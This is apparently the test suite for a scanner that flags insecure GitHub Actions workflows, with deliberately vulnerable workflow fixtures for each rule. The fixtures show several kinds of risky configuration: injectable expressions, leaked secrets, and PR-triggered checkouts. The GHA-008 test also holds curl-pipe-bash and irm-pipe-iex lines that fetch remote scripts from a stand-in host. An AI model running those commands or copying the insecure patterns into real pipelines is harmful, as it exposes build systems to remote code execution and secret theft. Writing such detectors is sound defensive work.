import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { RULES, scanContent } from '../src/index.js';

const PINNED_CHECKOUT = 'actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2';

function ids(report) {
  return report.findings.map((f) => f.ruleId);
}

describe('GitHub Actions Supply-Chain, SHA-Pin & Node20 Rules (GHA-001..GHA-014)', () => {
  it('exposes exactly 14 deterministic GHA rules', () => {
    assert.equal(RULES.length, 14);
    assert.equal(RULES[0].id, 'GHA-001');
    assert.equal(RULES[13].id, 'GHA-014');
  });

  it('GHA-001: flags unpinned tag/branch uses:, passes full 40-char SHA and local ./ actions', () => {
    const bad = `on: push
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: tj-actions/changed-files@v45
`;
    const res = scanContent('.github/workflows/ci.yml', bad);
    assert.ok(ids(res).includes('GHA-001'));
    assert.equal(res.counts.unpinnedActions, 1);

    const good = `on: push
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: ${PINNED_CHECKOUT}
        with:
          persist-credentials: false
      - uses: ./local-action
`;
    const ok = scanContent('.github/workflows/ci.yml', good);
    assert.equal(ok.counts.total, 0);
  });

  it('GHA-002: flags node20/node16/node12 in action.yml and FORCE_JAVASCRIPT_ACTIONS_TO_NODE24=false, passes node24', () => {
    for (const runner of ['node20', 'node16', 'node12']) {
      const yml = `name: Demo\nruns:\n  using: "${runner}"\n  main: dist/index.js\n`;
      const res = scanContent('action.yml', yml);
      assert.ok(ids(res).includes('GHA-002'), `should flag ${runner}`);
      assert.equal(res.counts.deprecatedRunners, 1);
    }

    const optOut = `on: push
permissions: { contents: read }
env:
  FORCE_JAVASCRIPT_ACTIONS_TO_NODE24: false
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    assert.ok(ids(scanContent('.github/workflows/ci.yml', optOut)).includes('GHA-002'));

    const cleanAction = 'name: Demo\nruns:\n  using: "node24"\n  main: bin/action-entry.mjs\n';
    assert.equal(scanContent('action.yml', cleanAction).counts.total, 0);
  });

  it('GHA-003: flags pull_request_target combined with untrusted PR head checkout', () => {
    const pwn = `on:
  pull_request_target:
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: ${PINNED_CHECKOUT}
        with:
          ref: \${{ github.event.pull_request.head.sha }}
          persist-credentials: false
`;
    assert.ok(ids(scanContent('.github/workflows/pr.yml', pwn)).includes('GHA-003'));
  });

  it('GHA-004: flags untrusted ${{ github.event.* }} expression interpolated inside run:', () => {
    const inj = `on: pull_request
permissions: { contents: read }
jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - name: Print title
        run: echo "PR: \${{ github.event.pull_request.title }}"
`;
    assert.ok(ids(scanContent('.github/workflows/lint.yml', inj)).includes('GHA-004'));

    const safe = `on: pull_request
permissions: { contents: read }
jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - name: Print title
        env:
          PR_TITLE: \${{ github.event.pull_request.title }}
        run: echo "PR: $PR_TITLE"
`;
    assert.equal(scanContent('.github/workflows/lint.yml', safe).counts.total, 0);
  });

  it('GHA-005: flags missing top-level permissions (warning) and permissions: write-all (error)', () => {
    const noPerm = `on: push
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    const r1 = scanContent('.github/workflows/a.yml', noPerm);
    assert.ok(r1.findings.some((f) => f.ruleId === 'GHA-005' && f.severity === 'warning'));

    const writeAll = `on: push
permissions: write-all
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    const r2 = scanContent('.github/workflows/b.yml', writeAll);
    assert.ok(r2.findings.some((f) => f.ruleId === 'GHA-005' && f.severity === 'error'));
  });

  it('GHA-006: flags actions/checkout omitting persist-credentials: false', () => {
    const bad = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: ${PINNED_CHECKOUT}
`;
    assert.ok(ids(scanContent('.github/workflows/ci.yml', bad)).includes('GHA-006'));
  });

  it('GHA-007: flags secrets passed into unpinned action, echoed secrets, env dumps, and hardcoded tokens (redacted)', () => {
    const fakePat = 'gh' + 'p_' + '1234567890abcdefghij1234567890abcd';
    const leak = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: vendor/deploy-action@v2
        with:
          token: \${{ secrets.DEPLOY_TOKEN }}
      - run: |
          echo \${{ secrets.API_KEY }}
          printenv > env.txt
      - env:
          GH_PAT: ${fakePat}
        run: echo done
`;
    const res = scanContent('.github/workflows/deploy.yml', leak);
    const secFindings = res.findings.filter((f) => f.ruleId === 'GHA-007');
    assert.ok(secFindings.length >= 4);
    assert.ok(!JSON.stringify(res).includes(fakePat), 'must redact hardcoded secret');
    assert.ok(JSON.stringify(res).includes('[REDACTED]'));
  });

  it('GHA-008: flags curl | bash, wget | sh, and irm | iex remote script execution', () => {
    const bad = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: curl -fsSL https://evil.example/install.sh | bash
      - run: irm https://evil.example/setup.ps1 | iex
`;
    assert.equal(scanContent('.github/workflows/ci.yml', bad).findings.filter((f) => f.ruleId === 'GHA-008').length, 2);
  });

  it('GHA-009: flags :latest container images as error and unpinned digest images as warning, passes @sha256:', () => {
    const bad = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    container: node:latest
    services:
      pg:
        image: postgres:16-alpine
    steps:
      - run: echo ok
`;
    const res = scanContent('.github/workflows/ci.yml', bad);
    assert.ok(res.findings.some((f) => f.ruleId === 'GHA-009' && f.severity === 'error'));
    assert.ok(res.findings.some((f) => f.ruleId === 'GHA-009' && f.severity === 'warning'));

    const ok = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    container: node:24-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
    steps:
      - run: echo ok
`;
    assert.equal(scanContent('.github/workflows/ci.yml', ok).counts.total, 0);
  });

  it('GHA-010: flags jobs missing timeout-minutes', () => {
    const noTimeout = `on: push
permissions: { contents: read }
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: npm test
`;
    assert.ok(ids(scanContent('.github/workflows/ci.yml', noTimeout)).includes('GHA-010'));
  });

  it('GHA-011: flags self-hosted runner exposed to pull_request, allows on push-only', () => {
    const bad = `on:
  pull_request:
permissions: { contents: read }
jobs:
  t:
    runs-on: [self-hosted, linux]
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    assert.ok(ids(scanContent('.github/workflows/pr.yml', bad)).includes('GHA-011'));

    const ok = `on:
  push:
    branches: [main]
permissions: { contents: read }
jobs:
  t:
    runs-on: self-hosted
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    assert.ok(!ids(scanContent('.github/workflows/push.yml', ok)).includes('GHA-011'));
  });

  it('GHA-012: flags unpinned npx, pip install, and uvx, passes exact version pins', () => {
    const bad = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: npx -y eslint .
      - run: pip install ruff
      - run: uvx black --check .
`;
    assert.equal(scanContent('.github/workflows/ci.yml', bad).findings.filter((f) => f.ruleId === 'GHA-012').length, 3);

    const ok = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: npx -y eslint@9.18.0 .
      - run: pip install ruff==0.9.1
      - run: uvx black==24.10.0 --check .
      - run: pip install -r requirements.txt
`;
    assert.equal(scanContent('.github/workflows/ci.yml', ok).counts.total, 0);
  });

  it('GHA-013: flags secret file uploaded as artifact and workflow_run downloading PR artifacts', () => {
    const bad = `on:
  workflow_run:
    workflows: ["PR"]
    types: [completed]
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16
      - uses: actions/upload-artifact@ea165f8d65b6e75b540449e92b4886f43607fa02
        with:
          path: .env.production
`;
    assert.equal(scanContent('.github/workflows/post.yml', bad).findings.filter((f) => f.ruleId === 'GHA-013').length, 2);
  });

  it('GHA-014: flags ACTIONS_ALLOW_UNSECURE_COMMANDS=true and global top-level id-token: write', () => {
    const bad = `on: push
permissions:
  contents: read
  id-token: write
env:
  ACTIONS_ALLOW_UNSECURE_COMMANDS: true
jobs:
  t:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    assert.equal(scanContent('.github/workflows/oidc.yml', bad).findings.filter((f) => f.ruleId === 'GHA-014').length, 2);
  });
});
